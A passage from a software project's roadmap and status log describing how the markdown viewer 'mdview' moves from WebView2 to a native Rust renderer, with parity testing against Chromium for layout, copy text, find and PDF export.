code): ~140 ms warm for a single-language document; a mixed 20-language document takes ~0.93 s on
first use because syntect compiles each grammar's regexes on demand, then ~130 ms for every later
document in the same process (grammar compilation is per-process, not per-document). Code-dense
documents scale with the amount of code, not just the markdown size. Exe is now 8,161,280 B (+2.23 MB over the
Phase 1 5.93 MB) — the price of an offline grammar engine; a default-only syntect set would be
7,539,200 B but loses TypeScript, TOML, INI, C#, and Kotlin, so feature parity wins. The same work
fixes a latent Phase 0 defect: the injected IPC token was used as a dot-property (`window.<hex>`), a
syntax error whenever the random token starts with a digit; the page and the close fallback now use
bracket-string access (`window["<hex>"]`), and the close script interpolates the token value with a
unit test pinning the form.

### Phase 3 — Keystone refactor: a real document model (weeks)
- Build `Block`/`Inline` enums from the same pulldown event stream; keep the HTML emitter as the first
  backend, then assert **byte parity** of old vs new emitter over the whole fixture corpus.
- Add `blocks`/`spans`/`text index` to the model so plain text, annotations, and find all have one
  source of truth.
- **Exit:** `HTML(old) == HTML(new)` byte-for-byte on every fixture; no behaviour change; the model is
  the only thing the UI consumes for structure; the emitter stays linear — measured ms/block and
  peak RSS on the 1 MB / 10k-block fixture do not regress against the old emitter.

**Status (2026-12-05) — model shipped, parity proven.** `src/doc.rs` now owns the parse: typed
`Block`/`Inline` enums, per-top-level-block `BlockSpan`s and a flat plain-text index, built from the
same pulldown stream. The HTML backend is a model walker (`Document::to_html`) that reproduces
pulldown's writer exactly (escaping is pulldown's own `pulldown-cmark-escape`, not a reimplementation).
`render_markdown_to_html` is now model-only; the old event writer survives as `#[cfg(test)]
render_markdown_reference`. Two tests pin the exit criterion over a corpus of the repo's five
markdown files plus 22 generated edge cases (headings with attributes, aligned tables, footnotes,
math, frontmatter, allow-listed/hostile HTML, tight/loose lists, tasks, alerts, every fence flavour,
CRLF, unicode, entities, media/image links, wide tables): `model_html_matches_the_event_writer_byte_for_byte`
and `model_spans_match_the_fast_path` both pass. The builder, HTML emitter, text-index walk and the
model's `Drop` are all iterative with explicit work stacks: 10,000 nested blockquotes, 2,000 nested
lists and 10,000 nested emphasis render byte-identically to the old writer on a 1 MiB thread stack
(`deep_nesting_does_not_overflow_the_stack`), where the first recursive cut aborted the process.
`block_spans()` uses `doc::spans_only`, a span-only event scan whose equality with the model spans is
pinned by the test above: on a 4 MB document it is 83 ms / 68.7 MB peak versus 196 ms / 166 MB for a
full model parse. Measured on a 1 MB / 31,850-block fixture in release: model 885 ms vs reference
895 ms, peak working set 38.3 MB vs 39.3 MB (no regression; the model is consumed as it is emitted),
output identical at 11,467,630 bytes. Exe: 8,222,208 B. Decision: the model is the shipping path;
the old writer and span scanner remain only under `#[cfg(test)]` as parity oracles.

### Phase 4 — Native reading renderer behind a flag (weeks–months)
- `parley` for text, own block flow, `tiny-skia` or `vello` for paint, own scroll container; math via
  RaTeX and diagrams via Merman (both return SVG, so the paint path is shared with `resvg`).
- Start narrow: headings, paragraphs, lists, quotes, code, rules, images, tables. Math/diagrams show a
  placeholder until Phase 7.
- **Exit:** a fixture corpus renders without WebView2 with per-block geometry within tolerance of the
  Chromium output, 60 fps scroll on a 1 MB document, and measured idle private RAM and frame-time on
  the corpus recorded against the §8.0 budget.

**Status (2026-12-06) — native reading renderer, behind `--native`.** `src/native/mod.rs` (cargo
feature `native`, off by default) opens a plain tao window, lays the document model out with `parley`
using the app's own CSS font stacks, rasterizes glyph outlines from `skrifa` and presents a CPU pixmap
with `softbuffer`. Headings (with the h1/h2 hairline rule), paragraphs, tight/loose lists, quotes, code
blocks, rules, tables and footnotes render; math/diagrams draw a labelled placeholder (Phase 7).
Local PNG/JPEG/GIF/WebP images resolve through the same `resolve_media_ref` the WebView path uses,
decode in-process and are placed aspect-preserved and clamped to the column; missing or remote images
fall back to alt text. High-DPI works: parley receives the display scale, fixed spacings scale, and
`ScaleFactorChanged` relayouts. Scrolling (wheel, arrows, PageUp/Down, Home/End), resize relayout, file
drop and Esc-to-exit work.

Painting is viewport-culled by block and by line; rasterized glyph coverage masks are cached by
(font, size, quarter-pixel phase) and alpha-blitted, so a dense 1 MB-paragraph viewport (2,208 glyphs)
paints in **~1.4 ms warm in release** (60 fps budget 16.7 ms). Nesting deeper than 24 levels is
flattened to text, so a 2 KB paste of 10k nested quotes cannot overflow the stack. Tests: 17 native
covering layout ordering, width-responsive wrapping, real ink, scroll clamping, deep nesting on a
1 MiB stack, mutation-checked culling with an independent pixel oracle, dense-viewport budget, mask
cache boundedness, image placement/scaling/alt fallback/painting, and the 2x-DPI height ratio.

`tools/compare-native-geometry.js` renders the same document in headless Chrome and natively and
compares per-block extents: on `docs/demo/field-notes.md` the median height error is **0 %**, total
height is within **0.0 %** (5584 vs 5582 px), max start drift is **7 px** (0.1 % of the document),
and the worst block is **2 %**. Every block is compared, media included; an analysed divergence is
pinned by index with a signed bound and a cause (the six fixtures pin Mermaid vs Merman and KaTeX
vs RaTeX metrics and two line-breaking policy differences), so a regression or a new divergence
fails. The tool fails on a block displaced by more than max(16 px, 0.4 % of the document), a median
height error over 2 %, any unpinned block off by 5 %, or a total height error over 5 %. Budget,
release: native window **22–31 MB working set / ~8–10 MB private** (WebView2 baseline in §8.0 is
306–334 MB); exe **8,222,720 B default** and **10,388,992 B** with the `native` feature. The Phase 4
exit criteria are met: the corpus renders without WebView2, per-block geometry is within the
documented tolerance, a 1 MB document scrolls inside the 60 fps frame budget, and frame-time/RAM
are recorded here. Remaining polish (not exit-blocking): h5/h6 letter-spacing (parley LetterSpacing
is now wired for table headers), header uppercase is applied only where UTF-8 offsets are preserved
(multi-char expansions such as ß -> SS keep their form), inline-code horizontal padding
(`.18em/.42em`, so code-heavy tables measure ~20 px narrow), mid-sentence inline images via parley
inline boxes, and CSS margin collapsing between blocks (the main remaining source of start drift).

### Phase 5 — Selection, copy, find, annotations (weeks)
- One selection model over the text index; find bar with highlight-all and per-tab search; annotation
  painting from text ranges.
- **Exit:** user-level parity tests for select-copy, Ctrl+F, and highlight anchor survival across edits.

**Status (2026-12-06) — selection and copy in the native renderer (slice 1).** `LaidOut` now carries
one text index for selection, copy, find and annotations: every placed text run appends its source
text and records its byte range, code-block lines and table cells included. A selection is an
anchor/focus byte pair over that index; `NativeView::position_at` hit-tests page-space points through
parley clusters (nearest run by vertical then horizontal distance using the painted line extent,
grapheme snapping, RTL-aware sides), and `selection_text` returns the exact index slice,
char-boundary clamped. Selection highlights paint behind the glyphs per line, merging contiguous
clusters, in the stylesheet's `::selection` colours for both themes. Mouse drag selects,
Shift-click extends, Ctrl/Cmd+A selects all, Ctrl/Cmd+C copies to the system clipboard (Win32
`CF_UNICODETEXT` with correct ownership on failure; `pbcopy`/`wl-copy`/`xclip`/`xsel` elsewhere),
and Escape clears the selection before exiting. Tests: **129 native** (10 new: index ownership and
reading order against an independent separator oracle, hit-test round trip through parley's
cluster math, nearest-run snapping, RTL caret walk, 2x-DPI physical hit testing, empty-cell hit,
exact index slice with reversed drags, select-all, highlight painted behind ink, clipboard round
trip), **101 default**; UI **156/156**; geometry **PASS**.

Copy parity is exact against Chromium, not approximated: `tools/compare-copy-parity.js` copies the
whole rendered document in headless Chrome with a real Ctrl+C and compares the clipboard text to
the native index character for character, blank lines included. The copied range is the contents of
`.markdown-body` - the document, which is what the native Ctrl+A selects - not the page as a whole:
a real page-wide Ctrl+A also copies the TOC pill's own label and menu entries when it is visible,
and that page chrome is deliberately not part of the document index. Chromium's block separators
depend on whether that pill is laid out, so the tool pins it visible (the state the app shows for
any scrollable document with two headings) rather than letting it decide the oracle text. On
`docs/demo/field-notes.md` both are **6835 characters** with 24 blank lines; on
`tools/parity/corpus.md` both are **1773 characters** with 15 blank lines.
Getting there pinned the actual serialization rules rather than guessing: a block boundary copies
as one newline and a paragraph boundary as a blank line; list markers and the checkbox glyph are
never copied (a checkbox contributes the following space); table cells join with tabs, a trailing
empty cell keeps its tab, and a block formula inside a cell replaces the tab with its line break;
footnote references and definitions carry the same numbers; a hard break
is a newline while a soft break is a space; HTML whitespace collapses (`white-space: normal`);
images copy their alt attribute verbatim (indexed as a paint-free `IndexOnly` entry that
highlights the image when selected), including math delimiters and spaces that never collapse.

The oracle is the page as rendered from the document model, **before** the KaTeX/Mermaid
enhancement: those bundles are presentation-only, and once they run Chromium's clipboard holds
their DOM fragments (for KaTeX, the MathML annotation *and* the glyph spans both serialize, so a
formula is copied twice). The native index copies the document text once - the text the model
contains - and the tool header states this divergence explicitly.

Blink's block separators are not a pure function of the document, so the tool pins the one page
state they depend on. `TextIterator::ExitNode` emits a block's trailing newline only when
`ShouldEmitNewlineAfterNode` finds a laid-out node later in the document (`text_iterator.cc`), and
the app wraps every block in `.md-block{display:contents}` - which that forward walk skips,
subtrees included. The TOC pill is therefore the only laid-out node after the content, and hiding
it (the app hides it for documents with fewer than two headings, and for pages that do not
scroll) silently drops every paragraph blank line and the final block newline. The pill is page
chrome, not document text, so the tool forces it visible - the state the app shows for any
scrollable document with two headings - before copying.

The index also models the cases where Chromium's iterator does not reach the end of the range.
The final separator is trimmed, except newlines emitted inside a table row: Chromium exits the
row before its end-of-range guard, so the clipboard keeps them (a table at the end copies its last
row terminator, and an empty display formula in the last cell copies its line break even with the
TOC hidden). A paragraph that contains only an image copies a single newline until real text
appears anywhere in the document, because `ExitNode` is gated on `last_text_node_` and alt text is
emitted as the element, not as a text node. When the document's last block ends in text that
carries its own newlines, Chromium stops at `past_end_node_` before handling the last one and
copies one newline fewer: n final hard breaks copy n-1 newlines, and a code block whose final line
is blank copies its text node minus that last newline (the pre's newlines are run content, not
separators). A separator stays only when a later block still reaches its exit node: scanning back
from the end, blocks that emit nothing at all (a void hr, an HTML block whose fragment leaves no
line box, an empty display formula, whitespace-only styled text) are skipped, and the first block
that does emit decides.
Containers, pre, headings and replaced elements keep the previous separator (measured:
`- one\n- \n` copies `one\n`, and `para\n\n```\n```\n` keeps `para\n\n`), while a document whose
last emitting block is ordinary text trims it (`hello\n\n---\n` copies `hello`). An HTML block is
inline content in a `display:contents` wrapper: its text collapses, `<br>` ends a line, `<img>` is a
replaced box (its alt text is copied even when empty), `<hr>` is an empty block and `<details>` is a
block whose generated summary reads "Details" and whose content is hidden unless `open` - the same
on screen and in print (measured: Chromium prints a closed details collapsed too).

A replaced element is content, not whitespace: it interrupts space collapsing (whitespace on
both sides survives, `<div>\n<img src=x>\n</div>` copies `<div>  </div>`), and it leaves the
iterator's last character on the element rather than on a newline. A following block boundary
therefore still emits its own newline (`- <img src=x><hr>` copies one), and a run continuing after
it is not at a line start (`- <img src=x>\n  more` copies ` more`). The exits of the page chrome
after the content are copied only when the kept tail is such a protected element - a replaced box
or a details summary: with the contents pill laid out (two or more headings) those add two
newlines, while a document ending in ordinary text, a code block or a table row terminator copies
none of them (measured per final block kind). The copy gate runs
`tools/parity/corpus.md`, `tools/parity/code-blank.md` (a fence ending in a blank line) and
`tools/parity/endings.md`, so the rules stay measured rather than assumed. The tool compares every
fixture
the same way - field-notes (which has display math and a Mermaid fence) and the media corpus
included - so any real difference still fails.

Still open for the Phase 5 exit: keyboard caret movement, the native annotation store wiring, and
the documented word-selection edge cases (shift+double-click after a click, shift+click after a
triple click, triple click in a hard-break paragraph or across an inline image). Drag auto-scroll
and double-click word selection are in (`2493aff`, `d55ae76`).

**Native window chrome (before Phase 8 can retire the WebView).** The native window needs the app's
own UI, not just the document: a tab strip drawn at the top of the client area (title, close, "+",
active state, hit-tested like any other rect), per-tab document/find/selection state, the open
dialog and the home list. Deliberately in-client: keeping OS window decorations means no
per-platform custom-chrome code (DWM, macOS full-size content view, Linux CSD) and identical
behaviour on all three targets; title-bar-embedded tabs are a separate, optional slice only if the
in-client strip ever proves insufficient.

**Find bar (2026-12-06).** Native find over the same text index: matching uses Unicode
full case folding (a 297-entry table for the code points whose fold differs from lowercase -
`ß`→`ss`, final sigma→sigma, ligatures) and Knuth-Morris-Pratt over the folded chars, so the scan
is linear with no backtracking on repetitive text and memory stays O(needle) via a ring of the last
needle folded chars. Matches cover whole original chars (ranges are never empty), are
non-overlapping and capped at 10k. Ctrl/Cmd+F opens it (seeded with the exact selection slice,
newlines included, so a multi-line selection can match itself), typing recomputes matches and
reveals the current one, Backspace edits, Enter/Shift+Enter wrap next/previous, Escape closes it
before the selection before the window. All matches paint in the accent at low alpha with the
current one stronger, behind the glyphs and under the selection - one line walk per run with a
binary search per cluster, O(clusters · log matches); index-only boxes (image alt text) cull by
viewport, binary-search their matches, highlight and reveal like text. The bar is an overlay card
whose text is never part of the
document index: it shows the last 512 chars taken from the end (O(1) in the query length), anchored
by the line's own offset and paragraph direction so RTL and mixed queries paint with the caret at
the logical end and the last logical run kept visible, glyphs clipped to the query area. Find
matches are recomputed when the layout generation changes (document or resize). Tests:
**211 native** (20 find tests: folding incl. σ/ς,
ß and a ligature, a 2000-case randomized comparison against a brute-force definition, the cap, wrap
navigation, seeding, reveal inside a multi-line paragraph, highlight pixels at a nonzero run offset,
bar clipping, RTL/LTR/mixed anchoring (bbox, overflow edges, wide opposing runs) and the anchor and
caret/run-span math against independent oracles, index-box culling and position-independent search
cost, image-alt highlight and reveal, document change, key handling), **111 default**; UI
**156/156**.

Unicode corpus (`tools/unicode-parity.md`): Arabic, Hebrew, Sorani Kurdish, Persian, mixed bidi,
Japanese, Chinese, Korean, Thai, Devanagari, Tamil, Khmer, combining marks, ZWJ emoji/flags/skin
tones, symbols, zero-width joiners, an unbreakable URL, RTL lists/tables and a multi-script code
block. Geometry against Chromium is **PASS** (median height error 0 %, max start drift 0 px, total
2.1 %). Copy text matches Chromium exactly, blank lines included (**1358 characters, 19 blank
lines**): the earlier report that Chromium copied the whole document with no blank lines at all was
the TOC pill being hidden for a document with fewer than two headings, which drops Blink's block
separators document-wide - the page-chrome effect the copy-parity note above explains and the tool
pins.

Footnote numbering is document-wide in both renderers: the reference writer is instantiated per
block, so its counter restarted and two different footnotes were both labelled "1"; the oracle is
renumbered (test-only) and `footnote_numbers_are_document_wide_in_both_renderers` pins 1,1,2 refs and
1,2 definitions on both sides.

### Phase 6 — Native printing (weeks)
- Pagination + `krilla` PDF. Keep the existing print CSS rules as the *spec*, not as input.
- **Exit:** "Save as PDF" from the native renderer produces a paginated, byte-stable PDF that matches
  the current output's page breaks on the fixture corpus.

### Phase 7 — Math and diagrams (weeks, not months)
- Swap KaTeX → RaTeX (`ratex-svg`/`ratex-pdf`) and Mermaid → Merman behind the same call sites; the
  renderer emits the SVG/PNG the engine returns.
- Diff RaTeX output against the current KaTeX goldens, and Merman SVG against the app's shipped
  Mermaid 11.4.1, over
  the fixture corpus; record every divergence with a decision (accept / shim / escalate).
- **Exit:** the JS bundles and KaTeX fonts are deleted; the parity report lists zero unexplained
  differences on the corpus.

**Status (2026-12-07) — first slice landed.** Math is laid out by RaTeX and diagrams by Merman, both
to SVG rasterized with `resvg` into the native layout: display equations are centred at KaTeX's
1.21em with its 1em margins, and a mermaid fence draws as its diagram (falling back to the code block
when Merman rejects it). The PDF export reuses the same layout, so math and diagrams print too. Copy
parity now runs on the full document with no math/diagram stripping: the index copies the
TeX/Mermaid source once, which is what Chromium copies before its presentation-only enhancement
rewrites the DOM. Geometry against Chromium is **PASS** (median height error 0 %, worst 2 %, max
start drift 7 px, total 0.1 %) with one pinned, explained media delta: Merman measures labels
deterministically instead of with the browser's system font (refactor.md already records
host-dependent Mermaid measurement as a documented Merman delta). Math glyphs are outlined from the
embedded KaTeX fonts, and media is kept as SVG text in the layout, rasterized lazily for visible
blocks with bounded caches: re-laying out a 20-diagram document at a new width costs a few
milliseconds instead of re-rendering and re-rasterizing every diagram (measured 4.3 ms in a debug
build; the red-team's independent probe measured 1.9 ms). The PDF rasterizes media at 3x (about
288 dpi) with a per-image pixel budget, so a printed diagram is not a 96 dpi screenshot. Two media
deltas are recorded rather than hidden: Merman's deterministic label measurement (above), and a
display equation wider than the reading column. The WebView keeps such a formula at natural size
inside `overflow-x:auto` (it clips and scrolls); the native view has no horizontal scrolling, so it
scales the formula down to the column instead - the whole formula stays visible, at a smaller size,
and the same fit rule is what print needs.

Inline math in running text is an inline box: the layout text carries a U+FFFC object at the
formula's position and a parley `InlineBox` reserves its width, height and baseline, so the formula
sits on the line's baseline like KaTeX's inline span. The box is an inline-block like KaTeX's
`.base`, and body text's strut is tall enough to cover the `.base` line box (verified against
Chromium: small formula and `\frac{1}{2}`: both lines 27.72 px; a nested fraction: Chromium
32.34 px, native 32.36 px). A display formula's block carries the floor explicitly: `.base` is a
line box at `line-height:1.2`, so it is never shorter than 1.2em of the formula's font size, and
the glyphs are centred in it. Inline math is laid out in TeX text style and
display math in display style, as KaTeX does (`$...$` is text style); laying inline math out in
display style made every fraction display-sized and every math line far taller. A display formula
is a block not only in a paragraph but in a heading too, even nested inside emphasis
(`# H $$\frac{1}{2}$$`: Chromium 199 px, native 198 px), split out with its 1em margins - resolved
at the heading's own font size, not at 1.21em - like `.math-display{display:block}`; inside a
table cell it is a block too: the cell stacks text lines around it, with KaTeX's 1em margins at
the cell font (an empty formula's two margins collapse into one), and the cell's copy puts a
non-empty formula on its own line ("a\nc\nb"). The heading line keeps a measured engine delta: KaTeX's
`.base` line box is 31.22 px at h3, 38.94 at h2 and 50.92 at h1 for short formulas - Blink takes
the max ascent from KaTeX_Main's root box and the max descent from KaTeX_Math's italic box - while
1.2em is 29.23, 35.94 and 47.92 there; RaTeX's box is the formula's glyph extent (28.39 px for
E=mc^2), so the inline box has no floor and the difference is pinned in corpus #9 (h3) and in
`tools/parity/h1-math.md` for h1. The glyphs are
the same size: the difference is the engines' font metrics. The copy index
keeps the TeX source, and the offset mapping between layout text and index (in both directions)
drives the caret, hit-testing, selection and the PDF's glyph-to-text mapping: clicking anywhere on
the box lands inside its source, and copying yields the source once. Table cells and headings lay
out through the same flat path.
A display formula inside a paragraph is a block of its own
(`.math-display{display:block}`), centred with KaTeX's 1em margins, with the surrounding text
continuing on a new line - and the spaces hugging a block formula collapse in the copy index, as
Chromium collapses them, including across block boundaries (a tight list item). A space that
belongs to an image's alt attribute never collapses or trims: Chromium copies the attribute
verbatim. An empty formula
is a block with no line box: its two margins collapse into one and nothing is painted, but it
still ends the line in the copy index ("Head\ning"), and a probe that waits for `.katex` instead
of the font gate measures it in Chromium (69.22 px in a heading, 71.94 px in emphasis). Document text
also keeps an LTR base direction in every block (the app
sets no `direction` CSS): an Arabic-only paragraph is an RTL run in an LTR paragraph,
left-aligned, exactly as in the WebView - an `Auto` base right-aligned the whole paragraph. Only
the find bar's query, a text field that follows its content, uses `Auto`.

**PDF block geometry (2026-12-07).** Word positions in the two PDFs are now measured, not just text
(`pdftotext -bbox`, words aligned by text): before the fix the dy median was -3.5 pt and the error
grew down each page. The causes were measured: the print layout works in screen units and shrinks
the drawing by `PRINT_FONT_PX/BODY`, which is right for font-relative lengths and wrong for
absolute CSS lengths (padding, borders, radii); `hr` and heading rules drew their line but never
advanced the flow by the box height; `pre`'s 1.4em margin used the body font instead of its own 84%
font; and parley's quantized metrics floored the half-leading above the baseline. The engine now
carries an absolute-length factor (equal to the DPI scale on screen, `scale/print_scale` for
print), rules advance by their box, `pre` margins use the pre font, and print disables metric
quantization. Headings implement `text-wrap:balance` (the app's CSS, Chromium applies it, native
did not): the narrowest width that keeps the line count, at most six lines, probed through the same
math-aware layout the draw uses. The H1 of field-notes wrapped at a different word before this and
moved every line below it. After the fixes the dy median is 0.70 pt on field-notes and 0.97 pt on
prose. The remaining tail is root-caused to engine differences, not hidden in a tolerance:
Chromium's platform font-metric selection (parley cannot match its hhea/win-metrics heuristic from
the same font files), Chromium's per-script fallback faces (Thai renders in Tahoma; the native
fallback stack now prefers Tahoma too, ahead of Leelawadee UI, and a Thai paragraph wraps at the
same width as Chromium's), and replaced media engines whose block heights differ (Mermaid vs
Merman, KaTeX vs RaTeX). The tool gates the median, gates the p90 against per-fixture pins whose
causes are the same engine deltas, caps any single word, and fails on any pair it had to drop.

**PDF export parity (2026-12-07).** `tools/compare-pdf-parity.js` prints the real app page in
headless Chrome and compares it with the native export of the same markdown: page count and paper
size always, and the extracted text - exactly for prose documents (whole document, so a page
boundary shift is reported rather than failed) or as a containment for documents with
math/diagrams. Extraction runs in content-stream order (`pdftotext -raw`): poppler's default mode
re-sorts by glyph boxes, and the emoji face's tall metrics make it reorder lines that are drawn in
the right place. Three extraction deltas are normalized with a stated cause instead of a tolerance:
poppler's bidi controls (the sources contain none), native's unordered-list marker (both sides
paint the dot - verified in rasterized pixels - but Chromium's has no text layer), and a broken
mermaid fence (Mermaid paints its error graphic in Chromium while native falls back to the source
code block). The corpus found and fixed real bugs: one shaped run feeds several glyph-run items, so
each style span drew the whole run (text extracted three times); krilla subtracts a glyph's
y-offset (PDF rise is up-positive) while the layout's y grows down, which drew every run a baseline
too high; a ligature glyph maps to the text of every cluster it covers ("fi", lam-alef); Han
fallback was a single Japanese UI font that lacks simplified-only characters (这) and
Common-script symbols had no fallback at all (⑀), so the font context appends the system's text
and symbol faces to the script's list; and a table header's uppercase display text is what the
PDF's glyphs map through while the copy index keeps the source casing. All four fixtures now pass:
prose.md and unicode-parity.md exactly (each with a page-boundary note), field-notes.md and
corpus.md by containment. Two more findings from that corpus: an item starting exactly on a sheet
boundary was drawn on both sheets (clipped at the bottom of one, whole at the top of the next) -
sheets are half-open now, with an invariant test that every painted item belongs to exactly one;
and a media document's page count is decided by the media engines' box heights: corpus.md now
needs the same 4 sheets on both sides (it needed 3 natively while a display formula in a cell was
a single inline run), and a page-count divergence is a failure, not a tolerance. Word positions
are measured too: the median vertical error is gated (0.70 pt on field-notes, 0.97 pt on prose, 1.23
pt on unicode-parity), the p90 is gated against a per-fixture pin whose cause is the replaced-media
block-height deltas (pin 18 pt on field-notes, measured 17.4; 8 pt where measured 3.6), and any
single word over 30 pt or any word pair over 500 pt apart on the same page fails. Emoji words are
the one documented exception to the top-edge check: poppler computes their box top from the Type 3
bitmap font's 63 pt bbox while both PDFs paint them on the line (PyMuPDF extracts both within 1 pt
of Chromium's line); their x and box bottom are still gated (1 pt and 5 pt). Tests: **264 native**,
**113 web-only** (`--no-default-features`); UI **156/156**; geometry **PASS**; copy parity **PASS**.

**Inline replaced boxes (2026-12-11).** A raw `<img>` inside a paragraph stays on the text line:
its bottom sits on the line's baseline, and the line box is the tallest ascent (strut or image)
plus the strut descent, so a mid-paragraph image grows its line like the page does (an 80 px
image in a wrapped three-line paragraph: web 102.33 px, native 102.33 px). Two things were
measured wrong before: the growth was discarded when the run continued after the image (the next
run overlapped it), and the strut split came from parley's typographic metrics, not the browser's.
A run continuing after the box shares its first line - it is laid out at the line top and shifted
onto the box's line, so only its later lines add height. The strut for that line is computed from
the font tables the way Blink resolves it: OS/2 typographic metrics when the font requests them,
the Windows metrics on Windows, hhea elsewhere, plus half-leading truncated to whole pixels. The
model reproduces Chrome's `fontBoundingBoxAscent`/baseline at four sizes, three line-heights and
three font stacks (serif, sans, mono); on Windows the 16.5 px serif strut is 19/8.72 px where
parley reports 17/11.

### Phase 8 — Decommission WebView2 (when 4–7 are green)
- Swap the default; keep the old path behind `--webview` for one release; delete `wry`/`tao`, CM6, and
  the remaining JS.
- **Exit:** no JS in the repo, no WebView2 dependency, idle RAM under the target, all 156+ behaviour
  checks green against the native driver.

**Phase 8 progress (2026-12-11).** The native renderer is the default entry (`default = ["native"]`,
`229014f`): `mdview` opens the native window, `--webview` keeps the WebView2 path for one release,
and `--native` stays an accepted alias. The native path takes the same single-instance lock and
receives remote opens (file/URL reads happen on the accepting thread), so a second launch opens a
tab in whichever instance is running. It now also has Ctrl+V paste - Explorer file lists open as
documents with their directory, text fills an empty tab or opens a new one - and the Ctrl+O file
dialog (`246f604`). Measured idle footprint of the debug build with one small document: **45.7 MB
working set, 8.5 MB private**, against 306-334 MB private for the WebView2 path.

`tao` is not deletable together with `wry`: the native window itself is a tao window. What goes is
the WebView2 path's use of wry and its page. Still open before the exit: the 156 behaviour checks
still run against the page as well as the native driver; `wry` and the CM6/JS assets stay until
every remaining check is ported and the suite runs natively.

The native driver now exists (`src/native/driver.rs`, `bd06828`): the window's keyboard handling is
one shared `Tabs::key` resolver, and twenty-eight behaviour checks from `tools/test-ui.js` run
against the driver headlessly - boot, Ctrl+T/Ctrl+W, closing the last tab (resets to a fresh empty
tab, matching the page), Tab cycling, tab-strip hit-testing, find open/type/close, the paste rule
(a pasted path opens the file and saves under it),
export/open requests, Escape, Ctrl+S, double-click rename, home search, the annotation palette,
propose/badge/panel, block-cell edit mode, the Ctrl+S cell contract, the whole-document source
view, the reading settings, the contents pill, the close-confirmation prompt, and the similarity
offer with annotation restore (`432d890`, `7ca463f`, `7c8c356`, `d434768`, `699a613`, `1141a98`,
`b227e5a`, `4dd0bb7`, `e6b5fb7`, `62cd004`, `66d6da4`, `4ea05a9`, `9da1ee8`, `21e7415`,
`7552a7c`, `7a1b519`, `b22f387`, `d8bb43f`). Saved-document identity is wired
through the same commits: each tab keeps its markdown source, origin and store row id; Ctrl+S saves
the active document (source kind/ref mirror the page's `sourceInfo`); the inline tab-title editor
commits with Enter/Tab and renames the store row. An empty tab paints the page's home panel -
welcome copy, Browse, a search field and the saved-document list (recents for an empty query, FTS
hits otherwise) - and clicking a row opens it in a new tab, while its delete box arms
("Delete?") before a second click within three seconds deletes. Clicking a painted highlight opens the
annotation palette: colour swatches update the row, a note field auto-saves as it is typed (a
highlight that already has a note reopens with it expanded and shows the page's note marker), and
delete arms then deletes. A
selection shows a Highlight button that saves the document first, stores it as an annotation and
deselects; a count badge toggles a panel listing every highlight with its note, and a row selects
and reveals its annotation (Ctrl+Shift+A toggles it too). Edit mode (Ctrl+E) opens a top-level
block's raw source in an in-flow cell on click: typing with wrapped painting and a caret, Shift+Enter
advance, Alt+Enter insert-below (a paragraph appended at EOF gets its own blank line), Ctrl+Enter
apply, plus document-level patch undo/redo (Ctrl+Z/Ctrl+Y)
and CRLF-preserving commits. The whole-document source view (Ctrl+Shift+E) shares that editing core,
applies as one undo patch and saves on apply. The reading settings (zoom, width, theme, fullscreen) are native too
and persist to the same prefs.json keys, as does the contents pill's docking: the pill lists every
heading, jumps to it on click and draws the scroll-progress ring. Closing a tab or the window
mid-edit (and Escape with unsaved text, whose answer is remembered) goes through the page's
Cancel / Discard / Save & close prompt. A pasted or opened document that matches a saved one shows
the page's similarity banner (Open saved / Dismiss, never a silent swap), and every path that
adopts a saved row restores its annotations, and Ctrl+S in a cell saves and keeps the editor open
(a second save never duplicates a new paragraph). The audit of the 147 named page checks against the
native suite is walked: each is covered by a driver check or a native unit test, or is a
page-architecture check with a documented native equivalent (the table below). The gaps it found -
a pasted tab always named "pasted", the palette staying open after a click away, a source-view
apply that did not save, an immediate home delete, no note marker - are fixed and checked. A
handful of purely cosmetic page assertions (toolbar button geometry, empty-state copy) have no
native counterpart because that chrome differs. The PDF output is gated separately by
`tools/compare-pdf-parity.js`. Deleting `wry`, CM6 and the JS assets waits for the one release
behind `--webview`, as the plan sequences it (confirmed 2026-12-11). GitHub Actions CI
(`.github/workflows/ci.yml`, `e0986b2`) runs the Windows build and suite and checks Linux and
macOS. The Win32 clipboard, file-dialog and window-owner code is split per platform
(`clipboard_text` / `clipboard_file_paths` / `pick_file_dialog`, `windows-sys` target-gated), and
the Linux x64 build was verified locally in WSL Ubuntu 24.04 (`cargo build` green, 2026-12-11);
macOS relies on CI. The Linux test suite runs green in WSL too (295 passed, 7 ignored,
`open_external` skipped: it needs a desktop browser), after fixing the local-media path plumbing
that assumed Windows separators and drive letters: on Unix a relative document base is made
absolute before resolution, so media URLs decode to paths the open-root confinement can match.

**Page-only checks and their native equivalents.** Some of the page's checks assert the web
architecture itself (the IPC bridge, CM6's DOM, async re-render races). Those cannot be ported
literally; the native side must satisfy the same user-visible contract by construction:

| page check | native equivalent |
|---|---|
| every request id is the bridge's own (`rN`); `save_document` carries `doc_id`, never the bridge id | No bridge exists: one typed `Tabs::key` resolver returns `KeyAction`s and store calls go through the typed `Store` API. A document's identity is its `saved_id`, and repeated saves/renames hit the same row (`ctrl_s_saves_and_rename_hits_the_same_row`). |
| optimistic highlight/recolor paints before the store write lands, then settles | The in-process store is synchronous: `palette_click` and `propose_selection` update the view state and the row in one action, asserted together by the driver. |
| a recolor click does not leak through to the underlying highlight | The palette hit-test consumes the click before the document sees it, and the editor stays on the clicked annotation. |
| same-color layers stack in one paint group; the innermost highlight wins a click | Per-annotation paint layers (`annotation_layers_and_bounds`) and min-by-range-length hit-testing (`open_annotation_at`, driver-checked). |
| a click during a re-render still opens its block; a late render does not tear the live cell out; typing still reaches it; the frozen edit repaints | There is no in-flight async render: paint, layout and input are one synchronous thread, so a cell cannot be replaced by a late reply. |
| the edit button is visible/disabled, and the rendered block is hidden while its cell is open | There is no page toolbar (Ctrl+E cannot toggle under the source view, driver-checked); the cell card replaces the block in flow and later items shift, restored exactly on close (`opening_a_cell_pushes_later_blocks_down_and_closing_restores_them`). |
| key events go through CM6 (`.cm-content`, `keyInSrc`, `keyInCell`) | The driver's `cell_text()` / `source_text()` read the native edit core, which the window drives through the same `Tabs::key` resolver. |

**Deletion checklist (after the `--webview` release).** Nothing here may run earlier: the release keeps the old path. Verified inventory at `ed6bf7d`:

- `Cargo.toml`: drop `wry`; fold the `native` feature's dependencies in as the only renderer (or keep the feature as default-only); fix the description/keywords still saying WebView2. `miniz_oxide` stays: the store compresses with it (`src/db.rs`).
- `src/main.rs`: remove the `wry` import, the `--webview` gate, the WebView2 window/IPC handler, the custom-protocol asset routes and the `include_bytes!` embedding of `frontend/` (36 lines mention webview/wry today); keep the native entry, store, prefs, dialogs and the Win32 clipboard.
